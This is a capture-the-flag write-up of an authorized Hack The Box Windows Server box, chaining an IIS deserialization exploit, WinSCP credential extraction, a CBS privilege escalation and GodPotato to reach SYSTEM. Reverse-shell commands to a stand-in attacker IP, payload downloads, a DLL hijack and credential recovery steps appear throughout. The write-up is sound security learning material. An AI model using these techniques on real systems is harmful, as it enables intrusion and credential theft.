# HTB DarkTrust — Writeup

> **Difficulty:** Medium  
> **Operating System:** Windows Server 2025 (Build 26100.33296)  
> **Services:** HTTPS (IIS 10.0), RDP (3389)  
> **Attack Chain:** CVE-2026-142748 → WinSCP Credential Extraction → CVE-2026-88235 (TrustFall) → GodPotato

> **Lab Notice:** This writeup documents an authorized Hack The Box environment. Replace all placeholders with values from your own HTB session. Credentials, IP addresses, and flags are intentionally excluded.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Initial Access — ORPHEUS-IIS](#2-initial-access--orpheus-iis-cve-2026-142748)
3. [Credential Extraction — WinSCP.ini](#3-credential-extraction--winscpini)
4. [Lateral Movement — RDP as Sarah](#4-lateral-movement--rdp-as-sarah)
5. [Privilege Escalation Part 1 — DAEDALUS-CBS](#5-privilege-escalation-part-1--daedalus-cbs)
6. [Privilege Escalation Part 2 — GodPotato](#6-privilege-escalation-part-2--godpotato-to-system)
7. [Flags](#7-flags)
8. [Cleanup](#8-cleanup)
9. [Attack Chain Summary](#9-attack-chain-summary)

---

## 1. Reconnaissance

### Initial Scan

First, identify the target IP address from your HTB connection.

```bash
nmap -sC -sV -p- --min-rate 5000 <TARGET_IP>
```

**Open ports:**

| Port | Service |
|---|---|
| 443/tcp | HTTPS — Microsoft IIS 10.0 |
| 3389/tcp | RDP |

### Web Enumeration

The target presents an IIS 10.0 landing page titled "DarkTrust Advisory" with a self-signed certificate for `DarkTrust`.

The TLS certificate mismatch (`DarkTrust` vs `dartrust.htb`) is expected in this lab.

Add the target hostname to your `/etc/hosts` file using the IP address discovered during your scan.

```bash
sudo nano /etc/hosts
```

Add:

```text
<TARGET_IP> dartrust.htb
```

Run directory enumeration:

```bash
gobuster dir -u https://dartrust.htb \
-w /usr/share/wordlists/dirb/common.txt \
-x php,html,txt,bak -k
```

> **Note:** The `-k` flag skips TLS certificate verification. This is useful when working with self-signed or mismatched certificates in authorized lab environments.

The application runs classic ASP.NET 4.0.30319 / .NET Framework 4.8.1 on IIS 10.0.

This stack is relevant to the vulnerability investigated in the next stage: **CVE-2026-142748 (NemesIIS)**.

---

## 2. Initial Access — ORPHEUS-IIS (CVE-2026-142748)

### Vulnerability Overview

CVE-2026-142748 is described in this lab as an unauthenticated remote code execution vulnerability affecting classic ASP.NET on IIS.

The issue involves improper ViewState deserialization combined with a predictable `machineKey`.

The public PoC, ORPHEUS-IIS, automates carrier discovery and in-memory execution.

### Exploitation

Clone the repository:

```bash
git clone https://github.com/0xyg3n/ORPHEUS-IIS.git
cd ORPHEUS-IIS
```

Start a listener in another terminal:

```bash
penelope -p 4444
```

Determine your attacker VPN IP from your own HTB connection.

Run the exploit:

```bash
./orpheus_iis.py \
-url https://dartrust.htb \
--insecure \
--reverse <ATTACKER_IP>:4444 \
--listen
```

### Successful Exploitation

The tool reports that the target is vulnerable and code execution has been achieved.

**Obtained identity:**

```text
dartrust\svc_web
```

The initial shell runs in the IIS service context.

### Post-Exploitation Enumeration

Check the current identity:

```powershell
whoami
whoami /priv
```

The `svc_web` account has a service token without an `INTERACTIVE` token.

This is important because the TrustFall privilege escalation technique used later requires an interactive session.

We therefore need to identify another way to obtain an interactive user session.

---

## 3. Credential Extraction — WinSCP.ini

### Finding WinSCP Configuration

During post-exploitation enumeration, investigate installed applications and configuration files.

WinSCP stores saved session information in `WinSCP.ini`.

On this target, the file is located at:

```text
C:\Program Files\WinSCP\WinSCP.ini
```

Inspect the configuration:

```powershell
type "C:\Program Files\WinSCP\WinSCP.ini"
```

Look for saved sessions and identify interesting usernames and destination hosts.

**Important:** Do not publish the encrypted password blob or any recovered credentials in your GitHub writeup.

### Decrypting the Password

The saved credential uses the encryption format identified during the lab.

Use `WinSCPPasswdExtractor` to examine the configuration:

```bash
pipx install WinSCPPasswdExtractor
pipx ensurepath
source ~/.bashrc
```

Run:

```bash
WinSCPPasswdExtractor --path WinSCP.ini
```

The tool reveals the saved session credentials.

**Your task:** Recover the password yourself and keep it private.

| Field | Information |
|---|---|
| Username | `sarah` |
| Password | Discover during the lab |
| Target | `dc.darktrust.htb` |
| Service | RDP (3389) |

Never commit recovered passwords, tokens or credential files to your public repository.

---

## 4. Lateral Movement — RDP as Sarah

### Why RDP?

The initial `svc_web` service token cannot trigger the TrustFall technique because it lacks an interactive logon session.

The recovered Sarah account provides an alternative authentication path.

RDP allows us to establish the required interactive session.

### Connecting

Use the credentials recovered during the previous stage.

```bash
xfreerdp /v:dartrust.htb \
/u:sarah \
/p:'<RECOVERED_PASSWORD>' \
/cert:ignore \
/dynamic-resolution \
+clipboard
```

Replace `<RECOVERED_PASSWORD>` with the password you recovered locally.

**Security note:** Avoid storing real passwords in shell history, screenshots, public documentation or Git commits.

### Verifying the Interactive Session

Open PowerShell after connecting:

```powershell
whoami
whoami /priv
```

Confirm that you have an interactive user session.

This satisfies the prerequisite for the next exploitation stage.

---

## 5. Privilege Escalation Part 1 — DAEDALUS-CBS (CVE-2026-88235)

### Vulnerability Overview

CVE-2026-88235 (TrustFall) is described as a privilege escalation vulnerability affecting the Windows Component-Based Servicing (CBS) stack.

A low-privilege interactive caller can obtain a privileged `ICbsSession9` COM object and use `CreateExternalTransformerExecutor` to perform privileged file operations.

### Why Not TrustFall.exe?

The public `TrustFall.exe` tool targets the `phoneinfo.dll` and WER `QueueReporting` components.

On Windows Server 2025 build `26100.33296`, its version table reports that the build is not listed.

The exploitation path used in this lab instead relies on DAEDALUS-CBS to write `tzres.dll` into:

```text
C:\Windows\System32\wbem\
```

### Downloading the Tool

Start an HTTP server on your Kali machine from the directory containing the required executable:

```bash
python3 -m http.server 8080
```

On the Windows target:

```powershell
curl http://<ATTACKER_IP>:8080/daedalus_cbs.exe -o daedalus_cbs.exe
```

### Step 1 — Check Vulnerability

```powershell
.\daedalus_cbs.exe check
```

The expected result indicates that:

- The caller has an interactive token.
- COM initialization succeeds.
- The privileged CBS session can be obtained.
- The external transformer executor is available.

A successful check reports:

```text
[VULNERABLE]
Low-privilege INTERACTIVE caller obtained the privileged executor.
```

### Step 2 — Generate the DLL

On Kali:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
LHOST=<ATTACKER_IP> \
LPORT=9001 \
-f dll \
-o tzres.dll
```

Serve the file through HTTP:

```bash
python3 -m http.server 8080
```

On the Windows target:

```powershell
curl http://<ATTACKER_IP>:8080/tzres.dll -o tzres.dll
```

### Step 3 — Write the DLL to a Protected Directory

Execute:

```powershell
.\daedalus_cbs.exe copy `
--src .\tzres.dll `
--dst C:\Windows\System32\wbem\tzres.dll
```

Successful execution reports:

```text
Executor::Install  0x00000000
Executor::Commit   0x00000000

[*] COPY DATA SUCCESS
```

The file operation is performed through the privileged CBS executor, bypassing Sarah's normal write restrictions.

### Step 4 — Trigger DLL Loading

Start a listener on Kali:

```bash
penelope -p 9001
```

On the target:

```powershell
systeminfo
```

The observed output includes:

```text
Loading TimeZone Information ...
ERROR: The remote procedure call failed.
```

> **Observation:** In this lab, the RPC error was associated with the DLL loading behavior and the resulting callback. Do not treat an RPC error alone as proof of successful exploitation; verify the resulting session.

### Shell Obtained

The resulting shell runs as:

```text
NT AUTHORITY\NETWORK SERVICE
```

We have successfully moved from the interactive Sarah session to the `NETWORK SERVICE` context.

---

## 6. Privilege Escalation Part 2 — GodPotato to SYSTEM

### Why GodPotato Works

`NETWORK SERVICE` has the `SeImpersonatePrivilege` privilege enabled.

GodPotato abuses Windows impersonation behavior to obtain a privileged SYSTEM token.

### Verify Privileges

Run:

```cmd
whoami /priv
```

Look for:

```text
SeImpersonatePrivilege
```

Confirm that its status is:

```text
Enabled
```

### Upload GodPotato

Download the executable from your local HTTP server:

```cmd
curl http://<ATTACKER_IP>:8080/GodPotato.exe -o GodPotato.exe
```

> **Note:** Verify that the downloaded file is the actual executable, not an HTTP error page.

### Execute

Test SYSTEM execution:

```cmd
.\GodPotato.exe -cmd "cmd /c whoami"
```

Expected identity:

```text
NT AUTHORITY\SYSTEM
```

### Establishing a Persistent SYSTEM Shell

GodPotato's `-cmd` argument has a command-length limitation.

For the reverse shell in this lab, using `nc.exe` avoids the long command-line issue.

Download Netcat:

```cmd
curl http://<ATTACKER_IP>:8080/nc.exe -o nc.exe
```

Start a listener on Kali:

```bash
penelope -p 9002
```

Execute:

```cmd
.\GodPotato.exe -cmd "cmd /c C:\Windows\Temp\nc.exe <ATTACKER_IP> 9002 -e cmd.exe"
```

### Verify SYSTEM Access

Once the connection is established:

```cmd
whoami
whoami /priv
```

Expected identity:

```text
nt authority\system
```

SYSTEM privileges are now available.

---

## 7. Flags

After obtaining SYSTEM access, locate the user and administrator flags.

User flag:

```cmd
type C:\Users\sarah\Desktop\user.txt
```

Root flag:

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

If the files are located elsewhere, investigate the user directories.

**GitHub publication rule:** Never publish actual HTB flags. Keep them private.

---

## 8. Cleanup

After completing the lab, remove the uploaded tools and restore any modified system files where appropriate.

### Restore the Original DLL

If the original file is available in the backup location:

```cmd
copy C:\Windows.old\Windows\System32\wbem\tzres.dll C:\Windows\System32\wbem\tzres.dll /Y
```

Alternatively, remove the malicious DLL if the lab instructions permit it and the original file does not need to be restored:

```cmd
del C:\Windows\System32\wbem\tzres.dll
```

### Remove Uploaded Tools

```cmd
del C:\Windows\Temp\GodPotato.exe
del C:\Windows\Temp\nc.exe
del C:\Windows\Temp\tzres.dll
```

Clean up the working directory and stop your local HTTP server and listeners.

---

## 9. Attack Chain Summary

| Stage | Identity | Technique |
|---|---|---|
| Initial Access | `svc_web` | ORPHEUS-IIS — CVE-2026-142748 |
| Credential Discovery | `sarah` | WinSCP.ini credential extraction |
| Lateral Movement | `sarah` | RDP interactive session |
| Privilege Escalation 1 | `NETWORK SERVICE` | DAEDALUS-CBS — CVE-2026-88235 |
| Privilege Escalation 2 | `SYSTEM` | GodPotato — SeImpersonatePrivilege |

### Key Takeaways

1. **Service tokens vs. interactive tokens:** Windows token types and logon contexts can determine whether a privilege escalation technique is usable.

2. **Credential discovery:** Application configuration files can expose saved credentials and create opportunities for lateral movement.

3. **Tool selection matters:** Different Windows builds may require different exploitation approaches. A tool that works on one build may fail on another.

4. **Command-line limitations:** Some exploitation tools impose command-length restrictions. Understanding these limitations helps with troubleshooting.

5. **DLL loading behavior:** Unexpected system errors should be investigated and correlated with observable exploitation results.

6. **Windows impersonation privileges:** `SeImpersonatePrivilege` can create a serious privilege escalation risk when improperly controlled.

7. **Security hygiene:** Never publish recovered credentials, private IP addresses, VPN details or actual flags in public repositories.

---

**End of Writeup**

*Documented as part of my Hack The Box cybersecurity learning journey.*
